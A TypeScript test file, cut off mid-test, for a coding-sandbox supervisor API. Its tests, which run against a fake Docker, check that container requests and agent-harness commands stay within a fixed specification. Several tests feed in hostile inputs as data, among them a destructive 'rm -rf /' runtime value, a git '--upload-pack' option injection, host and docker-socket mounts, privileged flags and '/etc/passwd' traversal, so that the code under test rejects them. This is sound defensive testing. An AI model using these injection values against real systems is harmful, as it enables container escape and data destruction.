import { execFileSync } from 'node:child_process';
import { EventEmitter } from 'node:events';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer, type Server, type Socket } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { PassThrough } from 'node:stream';

import { Hono } from 'hono';
import { describe, expect, it, vi } from 'vitest';

import { runProbe } from '../deployment/coding/egress-probe.mjs';
import {
    allocateSubnet,
    attachExec,
    authStatusOf,
    CODEX_OVERRIDES,
    containerSpec,
    createSandboxApi,
    CredentialRedactor,
    Tail,
    demuxLogs,
    EGRESS_LABEL,
    execPlan,
    GATEWAY_URL,
    GEMINI_NO_MCP,
    GROK_HOME,
    HARNESSES,
    LABELS,
    mountCodingSandboxes,
    networkMismatches,
    networkSpec,
    parseCreateRequest,
    probeVerdict,
    SANDBOX_TOOLS,
    sandboxConfig,
    sandboxNames,
    SIGN_IN_ARGV,
    SIGN_IN_SAVE_ARGV,
    signInContainerSpec,
    signInExecEnvironment,
    signInNames,
    signInSaverSpec,
    signInUrlOf,
    specMismatches,
    type SandboxConfig,
    withStdinOfLength,
} from '../deployment/computers/coding-sandbox.mjs';
import { hardenSupervisorSandboxes } from '../deployment/computers/harden-supervisor.mjs';

// CB-239: the computer supervisor's fixed-spec sandbox API, against
// a fake Docker. Nothing here starts a container.

const NS = 'company-brain';
const IMAGE = `socio-coding@sha256:${'a'.repeat(64)}`;
const IMAGE_ID = 'sha256:image-id-1';
const KEY = 'b'.repeat(64);
const PROXY_USER = Buffer.from('{"s":"sess-1"}').toString('base64url');
const PROXY_PASSWORD = 'p'.repeat(43);
const IDENTITY = {
    name: 'Rulo (Socio)',
    email: 'socio-a1b2c3d4@users.noreply.apps.example.com',
};
const env = (change: Record<string, string | undefined> = {}) => ({
    CODING_SANDBOX_IMAGE: IMAGE,
    ...change,
});
const config = (change: Record<string, string | undefined> = {}) => sandboxConfig(env(change), NS);

/** Docker's defaults for an unprivileged container (moby oci/defaults.go; the list grows across versions). */
const DOCKER_MASKED_PATHS = [
    '/proc/asound',
    '/proc/acpi',
    '/proc/interrupts',
    '/proc/kcore',
    '/proc/keys',
    '/proc/latency_stats',
    '/proc/timer_list',
    '/proc/timer_stats',
    '/proc/sched_debug',
    '/proc/scsi',
    '/sys/firmware',
    '/sys/devices/virtual/powercap',
];
const DOCKER_READONLY_PATHS = ['/proc/bus', '/proc/fs', '/proc/irq', '/proc/sys', '/proc/sysrq-trigger'];

const dockerError = (statusCode: number, message = `status ${statusCode}`) =>
    Object.assign(new Error(message), { statusCode });

// The fake mirrors Docker's JSON loosely: only the fields the supervisor
// reads and writes.
// oxlint-disable-next-line typescript/no-explicit-any -- Docker JSON
type DockerJson = any;

type ExecResult = { stdout?: string; stderr?: string; exitCode: number };

/**
 * An in-memory Docker with the calls the supervisor makes. `tamper` edits
 * what `inspect` reports after a create (an engine that ignored a field);
 * `onExec` answers execs; `probe` is the canary's stdout and exit code.
 */
class FakeDocker {
    calls: string[] = [];
    containers = new Map<string, DockerJson>();
    networks = new Map<string, DockerJson>();
    volumes = new Map<string, DockerJson>();
    images = new Map<string, DockerJson>([[IMAGE, { Id: IMAGE_ID }]]);
    /** Containers another caller is removing right now: Docker answers 409. */
    removing = new Set<string>();
    egress: DockerJson = {
        Id: 'egress-container-id',
        Labels: { [EGRESS_LABEL]: NS },
        State: 'running',
    };
    tamper?: (info: DockerJson) => void;
    probe: ExecResult = {
        stdout: '{"probe":"socio-egress-probe","v":1,"resolved":[],"reached":[],"tunnel":false}\n',
        exitCode: 0,
    };
    execs: Array<{ options: DockerJson; stdin: string }> = [];
    failExec = false;
    onExec: (options: DockerJson, stdin: string) => ExecResult | Promise<ExecResult> = () => ({
        stdout: 'ok',
        exitCode: 0,
    });

    modem = {
        demuxStream: (stream: DockerJson, out: DockerJson, err: DockerJson) => {
            stream.out = out;
            stream.err = err;
        },
    };

    private matches(labels: Record<string, string> | undefined, filters: DockerJson) {
        return (filters?.label ?? []).every((rule: string) => {
            const [key, value] = rule.split('=');
            return value === undefined ? key in (labels ?? {}) : labels?.[key] === value;
        });
    }

    async listContainers({ filters }: DockerJson) {
        this.calls.push('listContainers');
        const all = [
            ...(this.egress ? [this.egress] : []),
            ...[...this.containers.values()].map((entry) => ({
                Id: entry.info.Id,
                Labels: entry.info.Config.Labels,
                State: entry.info.State.Running ? 'running' : 'created',
                Created: 1_800_000_000,
            })),
        ];
        return all.filter(
            (entry) =>
                this.matches(entry.Labels, filters) && (!filters?.status || filters.status.includes(entry.State)),
        );
    }

    async listNetworks({ filters }: DockerJson) {
        return [...this.networks.values()]
            .filter((network) => this.matches(network.Labels, filters))
            .map((network) => structuredClone(network));
    }

    async listVolumes({ filters }: DockerJson) {
        return {
            Volumes: [...this.volumes.values()]
                .filter((volume) => this.matches(volume.Labels, filters))
                .map((volume) => structuredClone(volume)),
        };
    }

    async createVolume({ Name, Labels }: DockerJson) {
        this.calls.push(`createVolume ${Name}`);
        if (this.volumes.has(Name)) {
            throw dockerError(409);
        }
        this.volumes.set(Name, { Name, Labels });
    }

    getVolume(name: string) {
        return {
            inspect: async () => {
                const volume = this.volumes.get(name);
                if (!volume) {
                    throw dockerError(404);
                }
                return structuredClone(volume);
            },
            remove: async () => {
                this.calls.push(`removeVolume ${name}`);
                if (!this.volumes.delete(name)) {
                    throw dockerError(404);
                }
            },
        };
    }

    async createNetwork(spec: DockerJson) {
        this.calls.push(`createNetwork ${spec.Name}`);
        if (this.networks.has(spec.Name)) {
            throw dockerError(409);
        }
        const subnet = spec.IPAM.Config[0].Subnet;
        for (const network of this.networks.values()) {
            if (network.IPAM.Config[0].Subnet === subnet) {
                throw dockerError(403, 'Pool overlaps with other one on this address space');
            }
        }
        this.networks.set(spec.Name, {
            Name: spec.Name,
            Driver: spec.Driver,
            Internal: spec.Internal,
            EnableIPv6: spec.EnableIPv6,
            Attachable: spec.Attachable,
            IPAM: {
                Config: [
                    {
                        Subnet: subnet,
                        Gateway: subnet.replace(/\.\d+\/28$/, (m: string) => `.${Number(m.slice(1, -3)) + 1}`),
                    },
                ],
            },
            Labels: spec.Labels,
            Options: spec.Options,
            Containers: {},
        });
    }

    getNetwork(name: string) {
        return {
            inspect: async () => {
                const network = this.networks.get(name);
                if (!network) {
                    throw dockerError(404);
                }
                return structuredClone(network);
            },
            connect: async ({ Container }: DockerJson) => {
                this.calls.push(`connect ${name} ${Container}`);
                const network = this.networks.get(name);
                const [base] = network.IPAM.Config[0].Subnet.split('/');
                const parts = base.split('.').map(Number);
                parts[3] += 2 + Object.keys(network.Containers).length;
                network.Containers[Container] = {
                    IPv4Address: `${parts.join('.')}/28`,
                };
            },
            disconnect: async ({ Container }: DockerJson) => {
                this.calls.push(`disconnect ${name} ${Container}`);
                const network = this.networks.get(name);
                if (!network) {
                    throw dockerError(404);
                }
                // Docker's answer for a container that is not on the network.
                if (!network.Containers[Container]) {
                    throw dockerError(500, `container ${Container} is not connected to the network ${name}`);
                }
                delete network.Containers[Container];
            },
            remove: async () => {
                this.calls.push(`removeNetwork ${name}`);
                if (!this.networks.delete(name)) {
                    throw dockerError(404);
                }
            },
        };
    }

    getImage(ref: string) {
        return {
            inspect: async () => {
                const image = this.images.get(ref);
                if (!image) {
                    throw dockerError(404);
                }
                return image;
            },
        };
    }

    async createContainer(spec: DockerJson) {
        this.calls.push(`createContainer ${spec.name}`);
        if (this.containers.has(spec.name)) {
            throw dockerError(409);
        }
        const info: DockerJson = {
            Id: `id-${spec.name}`,
            Name: `/${spec.name}`,
            Image: this.images.get(spec.Image)?.Id,
            Config: {
                Image: spec.Image,
                User: spec.User,
                Entrypoint: spec.Entrypoint,
                Cmd: spec.Cmd,
                Env: spec.Env,
                Labels: spec.Labels,
                ExposedPorts: spec.ExposedPorts,
            },
            HostConfig: {
                // Docker fills its default masked and read-only /proc and /sys
                // paths when a create names none.
                MaskedPaths: [...DOCKER_MASKED_PATHS],
                ReadonlyPaths: [...DOCKER_READONLY_PATHS],
                ...structuredClone(spec.HostConfig),
            },
            Mounts: spec.HostConfig.Mounts.map((mount: DockerJson) => ({
                Type: mount.Type,
                ...(mount.Type === 'bind' ? { Source: mount.Source } : { Name: mount.Source }),
                Destination: mount.Target,
                RW: !mount.ReadOnly,
            })),
            NetworkSettings: { Networks: {} },
            State: { Running: false },
        };
        this.tamper?.(info);
        this.containers.set(spec.name, { spec, info });
    }

    getContainer(name: string) {
        const entry = () => {
            const found = this.containers.get(name);
            if (!found) {
                throw dockerError(404);
            }
            return found;
        };
        return {
            inspect: async () => structuredClone(entry().info),
            start: async () => {
                this.calls.push(`start ${name}`);
                const found = entry();
                found.info.State.Running = true;
                found.info.NetworkSettings.Networks = {
                    [found.info.HostConfig.NetworkMode]: {},
                };
            },
            remove: async () => {
                this.calls.push(`removeContainer ${name}`);
                entry();
                if (this.removing.has(name)) {
                    throw dockerError(409, `removal of container ${name} is already in progress`);
                }
                this.containers.delete(name);
            },
            wait: async () => ({ StatusCode: this.probe.exitCode }),
            logs: async () => {
                const text = Buffer.from(this.probe.stdout ?? '');
                const header = Buffer.alloc(8);
                header[0] = 1;
                header.writeUInt32BE(text.length, 4);
                return Buffer.concat([header, text]);
            },
            exec: async (options: DockerJson) => {
                entry();
                if (this.failExec) {
                    throw dockerError(500, 'exec failed');
                }
                const stream: DockerJson = new EventEmitter();
                let stdin = '';
                let result: ExecResult = { exitCode: -1 };
                // A command behind withStdinOfLength sees the end of its stdin
                // after that many bytes; the stream itself is never ended.
                const length = options.Cmd[2] === 'head -c "$0" | "$@"' ? Number(options.Cmd[3]) : undefined;
                let ran = false;
                const run = async () => {
                    if (ran) {
                        return;
                    }
                    ran = true;
                    this.execs.push({ options, stdin });
                    result = await this.onExec(options, stdin);
                    if (result.stdout) {
                        stream.out.write(Buffer.from(result.stdout));
                    }
                    if (result.stderr) {
                        stream.err.write(Buffer.from(result.stderr));
                    }
                    stream.emit('end');
                };
                stream.write = (chunk: string) => {
                    stdin += chunk;
                    if (length !== undefined && Buffer.byteLength(stdin) >= length) {
                        void run();
                    }
                    return true;
                };
                stream.end = () => void run();
                return {
                    start: async () => {
                        if (!options.AttachStdin) {
                            setImmediate(() => void run());
                        }
                        return stream;
                    },
                    inspect: async () => ({ ExitCode: result.exitCode }),
                };
            },
        };
    }
}

async function ready(change: Record<string, string | undefined> = {}) {
    const docker = new FakeDocker();
    const logs: string[] = [];
    const api = createSandboxApi({
        docker,
        config: config(change),
        log: (line) => logs.push(line),
    });
    return { docker, api, logs };
}

async function created(change: Record<string, string | undefined> = {}) {
    const setup = await ready(change);
    const answer = await setup.api.handle('POST', '/sandboxes', {
        sessionId: 'sess-1',
        volumeKey: KEY,
    });
    expect(answer.status).toBe(201);
    return { ...setup, answer };
}

async function started() {
    const setup = await created();
    const answer = await setup.api.handle('POST', '/sandboxes/sess-1/start', {
        proxyUser: PROXY_USER,
        proxyPassword: PROXY_PASSWORD,
    });
    expect(answer).toEqual({
        status: 200,
        body: { sessionId: 'sess-1', state: 'running' },
    });
    return setup;
}

const promptParams = (change: Record<string, unknown> = {}) => ({
    session: 'ses_01J9ABCDEF',
    model: 'qwen38',
    prompt: 'Rename the helper and run the tests.',
    identity: IDENTITY,
    ...change,
});

describe('configuration', () => {
    it('stays off without a digest-pinned image, a private pool or the built mode', () => {
        for (const [change, reason] of [
            [{ CODING_SANDBOX_IMAGE: undefined }, /not set/],
            [{ CODING_SANDBOX_IMAGE: 'socio-coding:latest' }, /pinned by digest/],
            [{ CODING_SANDBOX_IMAGE: 'socio-coding@sha256:abc' }, /pinned by digest/],
            [{ CODING_SANDBOX_IMAGE: 'sha256:abc' }, /local image ID/],
            [{ CODING_SANDBOX_IMAGE: `${'a'.repeat(64)}` }, /local image ID/],
            [{ CODING_SANDBOX_SUBNETS: '8.8.0.0/16' }, /private/],
            [{ CODING_SANDBOX_SUBNETS: '10.0.0.0/30' }, /private/],
            [{ CODING_EGRESS_MODE: 'intercept' }, /not built/],
            [{ CODING_SANDBOX_MAX_CPUS: 'lots' }, /CPUS/],
            [{ COMPUTER_RUNTIME: 'runsc; rm -rf /' }, /runtime/],
        ] as const) {
            const result = config(change);
            expect(result.enabled, JSON.stringify(change)).toBe(false);
            expect(result.reason).toMatch(reason);
        }
        expect(config()).toMatchObject({
            enabled: true,
            mode: 'virtual-hosts',
            ceilings: {
                cpus: 2,
                memoryBytes: 4 * 1024 ** 3,
                pids: 512,
                sandboxes: 8,
            },
        });
        expect(config({ COMPUTER_RUNTIME: 'runsc' }).runtime).toBe('runsc');
    });

    it('refuses every route but the self-test while off, without touching Docker', async () => {
        const docker = new FakeDocker();
        const api = createSandboxApi({
            docker,
            config: config({ CODING_SANDBOX_IMAGE: undefined }),
            log: () => {},
        });
        const answer = await api.handle('POST', '/sandboxes', {
            sessionId: 's',
            volumeKey: KEY,
        });
        expect(answer.status).toBe(503);
        expect(answer.body.error).toMatch(/off: CODING_SANDBOX_IMAGE/);
        expect((await api.handle('POST', '/sandboxes/self-test')).body).toMatchObject({ ok: false });
        expect(docker.calls).toEqual([]);
    });
});

describe('requests carry no spec', () => {
    it('refuses an image, mount, capability, command or any other field', async () => {
        const { api, docker } = await ready();
        for (const extra of [
            { image: 'alpine' },
            { Image: 'alpine' },
            { mounts: ['/:/host'] },
            { Binds: ['/var/run/docker.sock:/var/run/docker.sock'] },
            { capAdd: ['SYS_ADMIN'] },
            { privileged: true },
            { cmd: ['sh', '-c', 'id'] },
            { entrypoint: 'sh' },
            { network: 'host' },
            { env: ['HTTP_PROXY='] },
            { user: 'root' },
        ]) {
            const answer = await api.handle('POST', '/sandboxes', {
                sessionId: 'sess-1',
                volumeKey: KEY,
                ...extra,
            });
            expect(answer.status, JSON.stringify(extra)).toBe(400);
            expect(answer.body.error).toMatch(/is not accepted/);
        }
        for (const body of [
            { sessionId: '../etc', volumeKey: KEY },
            { sessionId: '-rm', volumeKey: KEY },
            { sessionId: 'selftest', volumeKey: KEY },
            { sessionId: 'x'.repeat(65), volumeKey: KEY },
            { sessionId: 'sess-1', volumeKey: 'B'.repeat(64) },
            { sessionId: 'sess-1', volumeKey: '../../x' },
            { sessionId: 'sess-1', volumeKey: KEY, cpus: '2' },
            [],
            'text',
        ]) {
            expect((await api.handle('POST', '/sandboxes', body)).status, JSON.stringify(body)).toBe(400);
        }
        for (const body of [
            { proxyUser: PROXY_USER, proxyPassword: PROXY_PASSWORD, image: 'x' },
            { proxyUser: 'a b', proxyPassword: PROXY_PASSWORD },
            { proxyUser: PROXY_USER, proxyPassword: 'short' },
            { proxyUser: `${PROXY_USER}@evil:1/`, proxyPassword: PROXY_PASSWORD },
        ]) {
            expect((await api.handle('POST', '/sandboxes/sess-1/start', body)).status).toBe(400);
        }
        expect(docker.calls.filter((call) => /create|start|connect/.test(call))).toEqual([]);
    });

    it('clamps resource numbers to the supervisor’s ceilings', () => {
        const limits = config({
            CODING_SANDBOX_MAX_MEMORY_BYTES: String(2 * 1024 ** 3),
        });
        const parsed = parseCreateRequest(
            { sessionId: 's1', volumeKey: KEY, cpus: 64, memoryBytes: 1e15, pids: 3 },
            limits,
        );
        expect(parsed).toEqual({
            ok: true,
            value: {
                sessionId: 's1',
                volumeKey: KEY,
                cpus: 2,
                memoryBytes: 2 * 1024 ** 3,
                pids: 64,
            },
        });
        expect(parseCreateRequest({ sessionId: 's1', volumeKey: KEY }, limits)).toMatchObject({
            value: { cpus: 2, memoryBytes: 2 * 1024 ** 3, pids: 512 },
        });
    });

    it('takes execs only from the fixed set, with no shell and the prompt on stdin', () => {
        const limits = config();
        for (const [kind, params] of [
            ['shell', { command: 'id' }],
            ['bash', {}],
            ['exec', { argv: ['sh', '-c', 'id'] }],
            ['status', { argv: ['id'] }],
            ['prompt', promptParams({ env: ['X=1'] })],
            ['prompt', promptParams({ session: '--server=http://x' })],
            ['prompt', promptParams({ model: 'm --agent x' })],
            ['prompt', promptParams({ prompt: '' })],
            ['prompt', promptParams({ prompt: 'x'.repeat(256 * 1024 + 1) })],
            [
                'prompt',
                promptParams({
                    identity: { name: 'Ada Example', email: 'ada@example.com' },
                }),
            ],
            [
                'prompt',
                promptParams({
                    identity: { name: 'Rulo (Socio)', email: 'rulo@example.com' },
                }),
            ],
            [
                'setup',
                {
                    repository: 'acme/widgets;id',
                    base: 'main',
                    branch: 'socio/rulo/a1b2',
                    identity: IDENTITY,
                },
            ],
            [
                'setup',
                {
                    repository: 'acme/../etc',
                    base: 'main',
                    branch: 'socio/rulo/a1b2',
                    identity: IDENTITY,
                },
            ],
            [
                'setup',
                {
                    repository: 'acme/widgets',
                    base: '--upload-pack=touch /tmp/x',
                    branch: 'socio/rulo/a1b2',
                    identity: IDENTITY,
                },
            ],
            [
                'setup',
                {
                    repository: 'acme/widgets',
                    base: 'main',
                    branch: 'socio/../main',
                    identity: IDENTITY,
                },
            ],
            [
                'setup',
                {
                    repository: 'acme/widgets',
                    base: 'main@{1}',
                    branch: 'socio/rulo/a1b2',
                    identity: IDENTITY,
                },
            ],
            ['diff', { base: 'main', path: '-p' }],
            ['diff', { base: 'main', path: '../outside' }],
            ['diff', { base: 'main', path: ':(top)x' }],
            ['diff', { base: 'main', path: '.git/config' }],
            ['diff', { base: 'main', path: '/etc/passwd' }],
            ['token', { token: 'cbsa_' + 'x'.repeat(43) }],
            ['token', { token: 'cbgw_short' }],
        ] as const) {
            const plan = execPlan(kind, params, limits);
            expect(plan.ok, `${kind} ${JSON.stringify(params).slice(0, 80)}`).toBe(false);
        }
        const prompt = execPlan('prompt', promptParams(), limits);
        if (!prompt.ok) {
            throw new Error(prompt.reason);
        }
        expect(prompt.value.argv).toEqual([
            'timeout',
            '-k',
            '10s',
            '1200s',
            'opencode',
            'run',
            '--standalone',
            '--format',
            'json',
            '--session',
            'ses_01J9ABCDEF',
            '--model',
            'socio/qwen38',
            '--auto',
        ]);
        expect(prompt.value.argv).not.toContain('serve');
        expect(prompt.value.stdin).toBe('Rename the helper and run the tests.');
        expect(prompt.value.argv.join(' ')).not.toContain('Rename');
        expect(prompt.value.env.join(' ')).not.toContain('Rename');
        expect(prompt.value.env).toContain('GIT_AUTHOR_NAME=Rulo (Socio)');
        expect(prompt.value.env).toContain(`GIT_COMMITTER_EMAIL=${IDENTITY.email}`);
        const content = prompt.value.env.find((entry) => entry.startsWith('OPENCODE_CONFIG_CONTENT='));
        expect(JSON.parse(content!.split('=').slice(1).join('='))).toEqual({
            model: 'socio/qwen38',
            providers: { socio: { models: { qwen38: { name: 'qwen38' } } } },
        });
        // A session on the person's own plan: the Responses provider,
        // still only the gateway; any other API is refused.
        const responses = execPlan('prompt', promptParams({ model: 'personal-chatgpt', api: 'responses' }), limits);
        if (!responses.ok) {
            throw new Error(responses.reason);
        }
        expect(responses.value.argv).toContain('socio-responses/personal-chatgpt');
        const plan = responses.value.env.find((entry) => entry.startsWith('OPENCODE_CONFIG_CONTENT='));
        expect(JSON.parse(plan!.split('=').slice(1).join('='))).toEqual({
            model: 'socio-responses/personal-chatgpt',
            providers: {
                'socio-responses': {
                    models: { 'personal-chatgpt': { name: 'personal-chatgpt' } },
                },
            },
        });
        for (const api of ['messages', 'anthropic', '', 1]) {
            expect(execPlan('prompt', promptParams({ api }), limits).ok, String(api)).toBe(false);
        }
        // Longer prompts are clamped to the supervisor's ceiling.
        const long = execPlan('prompt', promptParams({ seconds: 99_999 }), limits);
        expect(long.ok && long.value.argv[3]).toBe('1200s');
        // Socio's own Git commands never run planted hooks or drivers.
        for (const kind of ['status', 'diff', 'changes'] as const) {
            const plan = execPlan(kind, kind === 'status' ? {} : { base: 'main' }, limits);
            if (!plan.ok) {
                throw new Error(plan.reason);
            }
            const argv = plan.value.argv.join(' ');
            expect(argv).toContain('-c core.hooksPath=/dev/null');
            expect(argv).toContain('-c core.fsmonitor=false');
            expect(argv).toContain('-c core.pager=cat');
            if (kind !== 'status') {
                expect(argv).toContain('--no-ext-diff');
                expect(argv).toContain('--no-textconv');
                expect(plan.value.env).toContain('GIT_LITERAL_PATHSPECS=1');
            }
        }
        const diff = execPlan('diff', { base: 'main', path: 'src/a b.ts' }, limits);
        expect(diff.ok && diff.value.argv.slice(-2)).toEqual(['--', 'src/a b.ts']);
        const setup = execPlan(
            'setup',
            {
                repository: 'acme/widgets',
                base: 'main',
                branch: 'socio/rulo/a1b2',
                identity: IDENTITY,
            },
            limits,
        );
        expect(setup.ok && setup.value.argv.slice(4)).toEqual([
            '/usr/local/lib/socio/setup',
            'acme/widgets',
            'main',
            'socio/rulo/a1b2',
        ]);
        const token = execPlan('token', { token: `cbgw_${'t'.repeat(43)}` }, limits);
        expect(token.ok && token.value.argv.slice(4)).toEqual(['/usr/local/lib/socio/write-token']);
        expect(token.ok && token.value.stdin).toBe(`cbgw_${'t'.repeat(43)}`);
        for (const kind of ['token', 'setup', 'prompt', 'status', 'diff', 'changes'] as const) {
            const params =
                kind === 'token'
                    ? { token: `cbgw_${'t'.repeat(43)}` }
                    : kind === 'setup'
                      ? {
                            repository: 'acme/widgets',
                            base: 'main',
                            branch: 'socio/rulo/a1b2',
                            identity: IDENTITY,
                        }
                      : kind === 'prompt'
                        ? promptParams()
                        : kind === 'status'
                          ? {}
                          : { base: 'main' };
            const plan = execPlan(kind, params, limits);
            if (!plan.ok) {
                throw new Error(plan.reason);
            }
            expect(plan.value.argv[0]).toBe('timeout');
            expect(plan.value.argv).not.toContain('sh');
            expect(plan.value.argv).not.toContain('-lc');
        }
    });
});

describe('the coding agents a prompt may run (CB-326)', () => {
    const limits = config();
    const THREAD = '0199a213-81c0-7800-8aa1-bbab2a035a53';
    const plan = (change: Record<string, unknown>) => {
        const made = execPlan('prompt', promptParams(change), limits);
        if (!made.ok) {
            throw new Error(made.reason);
        }
        return made.value;
    };

    it('runs OpenCode when no harness is named, as before, and takes it by name too', () => {
        expect(HARNESSES).toEqual(['opencode', 'codex', 'claude-code', 'gemini-cli', 'grok']);
        expect(plan({ harness: 'opencode' })).toEqual(plan({}));
        expect(plan({}).argv.slice(4, 6)).toEqual(['opencode', 'run']);
    });

    it('refuses a harness outside the allowlist, a session that isn’t the harness’s, and api for others', () => {
        for (const change of [
            { harness: 'aider' },
            { harness: 'Codex' },
            { harness: 'gemini' },
            { harness: 'gemini-cli', session: 'latest' },
            { harness: 'gemini-cli', session: '1' },
            { harness: 'grok', session: 'my title' },
            { harness: 'grok', api: 'chat' },
            { harness: 'gemini-cli', api: 'responses' },
            { harness: 'grok', model: '-m x' },
            { harness: 'grok', model: 'a"b' },
            { harness: '' },
            { harness: ['codex'] },
            { harness: 'codex', session: '--last' },
            { harness: 'codex', session: 'ses_01J9ABCDEF' },
            { harness: 'claude-code', session: `${THREAD} --x` },
            { harness: 'claude-code', session: '' },
            { harness: 'codex', api: 'responses' },
            { harness: 'claude-code', api: 'chat' },
            { harness: 'codex', model: '-c model_provider=x' },
            // OpenCode still needs its session.
            { harness: 'opencode', session: undefined },
        ]) {
            expect(execPlan('prompt', promptParams(change), limits).ok, JSON.stringify(change)).toBe(false);
        }
    });

    it('runs codex exec through the gateway only, with its token from the file, the prompt on stdin', () => {
        const fresh = plan({ harness: 'codex', session: undefined });
        const overrides = CODEX_OVERRIDES.flatMap((value) => ['-c', value]);
        expect(fresh.argv).toEqual([
            'timeout',
            '-k',
            '10s',
            '1200s',
            `${SANDBOX_TOOLS}/with-token`,
            'SOCIO_GATEWAY_TOKEN',
            'codex',
            'exec',
            '--json',
            '--color',
            'never',
            '--skip-git-repo-check',
            '--dangerously-bypass-approvals-and-sandbox',
            '--model',
            'qwen38',
            ...overrides,
            '-',
        ]);
        expect(CODEX_OVERRIDES).toEqual(
            expect.arrayContaining([
                'model_provider="socio"',
                `model_providers.socio.base_url="${GATEWAY_URL}/v1"`,
                'model_providers.socio.env_key="SOCIO_GATEWAY_TOKEN"',
                'model_providers.socio.wire_api="responses"',
                'model_providers.socio.requires_openai_auth=false',
                'approval_policy="never"',
                'check_for_update_on_startup=false',
                'web_search="disabled"',
            ]),
        );
        expect(GATEWAY_URL).toBe('http://gateway.socio.internal');
        // No OpenAI host, login or key anywhere; the token isn't in argv or env.
        const all = [...fresh.argv, ...fresh.env].join(' ');
        expect(all).not.toMatch(/openai\.com|chatgpt\.com|OPENAI_API_KEY|cbgw_|login/);
        expect(fresh.stdin).toBe('Rename the helper and run the tests.');
        expect(all).not.toContain('Rename');
        expect(fresh.workdir).toBe('/work/repo');
        expect(fresh.env).toContain('GIT_AUTHOR_NAME=Rulo (Socio)');
        // The next prompt resumes the thread its output named.
        const resumed = plan({ harness: 'codex', session: THREAD });
        expect(resumed.argv.slice(-3)).toEqual(['resume', THREAD, '-']);
    });

    it('runs claude -p at the gateway’s Messages endpoint with telemetry, updates and betas off', () => {
        const fresh = plan({ harness: 'claude-code', session: undefined });
        expect(fresh.argv).toEqual([
            'timeout',
            '-k',
            '10s',
            '1200s',
            `${SANDBOX_TOOLS}/with-token`,
            'ANTHROPIC_AUTH_TOKEN',
            'claude',
            '-p',
            '--output-format',
            'stream-json',
            '--verbose',
            '--model',
            'qwen38',
            '--permission-mode',
            'bypassPermissions',
            '--strict-mcp-config',
            '--disallowedTools',
            'WebFetch',
            'WebSearch',
        ]);
        expect(fresh.env).toEqual(
            expect.arrayContaining([
                'ANTHROPIC_BASE_URL=http://gateway.socio.internal',
                'ANTHROPIC_MODEL=qwen38',
                'ANTHROPIC_DEFAULT_HAIKU_MODEL=qwen38',
                'ANTHROPIC_SMALL_FAST_MODEL=qwen38',
                'CLAUDE_CODE_SUBAGENT_MODEL=qwen38',
                'CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1',
                'DISABLE_AUTOUPDATER=1',
                'DISABLE_TELEMETRY=1',
                'DISABLE_ERROR_REPORTING=1',
                'CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS=1',
                'GIT_AUTHOR_NAME=Rulo (Socio)',
            ]),
        );
        const all = [...fresh.argv, ...fresh.env].join(' ');
        expect(all).not.toMatch(/anthropic\.com|claude\.ai|ANTHROPIC_API_KEY=|cbgw_|dangerously/);
        expect(fresh.stdin).toBe('Rename the helper and run the tests.');
        expect(all).not.toContain('Rename');
        expect(plan({ harness: 'claude-code', session: THREAD }).argv.slice(-2)).toEqual(['--resume', THREAD]);
    });

    it('runs gemini headless at the gateway’s Gemini API, with its key from the file and no MCP (CB-326)', () => {
        const fresh = plan({ harness: 'gemini-cli', session: undefined });
        expect(fresh.argv).toEqual([
            'timeout',
            '-k',
            '10s',
            '1200s',
            `${SANDBOX_TOOLS}/with-token`,
            'GEMINI_API_KEY',
            'gemini',
            '--output-format',
            'stream-json',
            '--model',
            'qwen38',
            '--approval-mode',
            'yolo',
            '--allowed-mcp-server-names',
            GEMINI_NO_MCP,
        ]);
        expect(fresh.env).toEqual(
            expect.arrayContaining([
                'GOOGLE_GEMINI_BASE_URL=http://gateway.socio.internal',
                'GEMINI_MODEL=qwen38',
                'SOCIO_GEMINI_MODEL=qwen38',
                'GEMINI_CLI_SYSTEM_SETTINGS_PATH=/etc/gemini-cli/settings.json',
                'GEMINI_CLI_TRUST_WORKSPACE=true',
                'GEMINI_CLI_NO_RELAUNCH=true',
                'GEMINI_TELEMETRY_ENABLED=false',
                'GIT_AUTHOR_NAME=Rulo (Socio)',
            ]),
        );
        const all = [...fresh.argv, ...fresh.env].join(' ');
        expect(all).not.toMatch(/googleapis\.com|google\.com|GEMINI_API_KEY=|GOOGLE_API_KEY|cbgw_|GOOGLE_GENAI_USE/);
        expect(fresh.stdin).toBe('Rename the helper and run the tests.');
        expect(all).not.toContain('Rename');
        expect(plan({ harness: 'gemini-cli', session: THREAD }).argv.slice(-2)).toEqual(['--resume', THREAD]);
    });

    it('runs grok headless through grok-socio, the prompt from stdin, web search and updates off (CB-326)', () => {
        const fresh = plan({ harness: 'grok', session: undefined });
        expect(fresh.argv).toEqual([
            'timeout',
            '-k',
            '10s',
            '1200s',
            `${SANDBOX_TOOLS}/with-token`,
            'SOCIO_GATEWAY_TOKEN',
            `${SANDBOX_TOOLS}/grok-socio`,
            'qwen38',
            '--output-format',
            'streaming-json',
            '--prompt-file',
            '/dev/stdin',
            '--model',
            'socio',
            '--yolo',
            '--disable-web-search',
            '--no-auto-update',
        ]);
        expect(fresh.env).toEqual(
            expect.arrayContaining([
                `GROK_HOME=${GROK_HOME}`,
                'GROK_DISABLE_AUTOUPDATER=1',
                'GROK_MEMORY=0',
                'GROK_FEEDBACK_ENABLED=false',
                'GIT_AUTHOR_NAME=Rulo (Socio)',
            ]),
        );
        expect(GROK_HOME.startsWith('/tmp/home/')).toBe(true);
        const all = [...fresh.argv, ...fresh.env].join(' ');
        expect(all).not.toMatch(/x\.ai|grok\.com|XAI_API_KEY|cbgw_/);
        expect(fresh.stdin).toBe('Rename the helper and run the tests.');
        expect(all).not.toContain('Rename');
        expect(plan({ harness: 'grok', session: THREAD }).argv.slice(-2)).toEqual(['--resume', THREAD]);
    });

    it('starts a harness only through with-token, which names one variable and one agent', () => {
        const script = readFileSync(join(import.meta.dirname, '..', 'deployment/coding/with-token'), 'utf8');
        expect(script).toMatch(/^set -eu$/m);
        expect(script).toContain('SOCIO_GATEWAY_TOKEN|ANTHROPIC_AUTH_TOKEN|GEMINI_API_KEY) ;;');
        expect(script).toContain('codex|claude|gemini|/usr/local/lib/socio/grok-socio) ;;');
        expect(script).toContain('token=$(cat /run/socio/token)');
        expect(script).not.toMatch(/\beval\b/);
    });
});

describe('diffs the person reads', () => {
    it('shows content however the workspace marks files binary', () => {
        const dir = mkdtempSync(join(tmpdir(), 'socio-g-g-'));
        try {
            const repo = join(dir, 'repo');
            const home = join(dir, 'home');
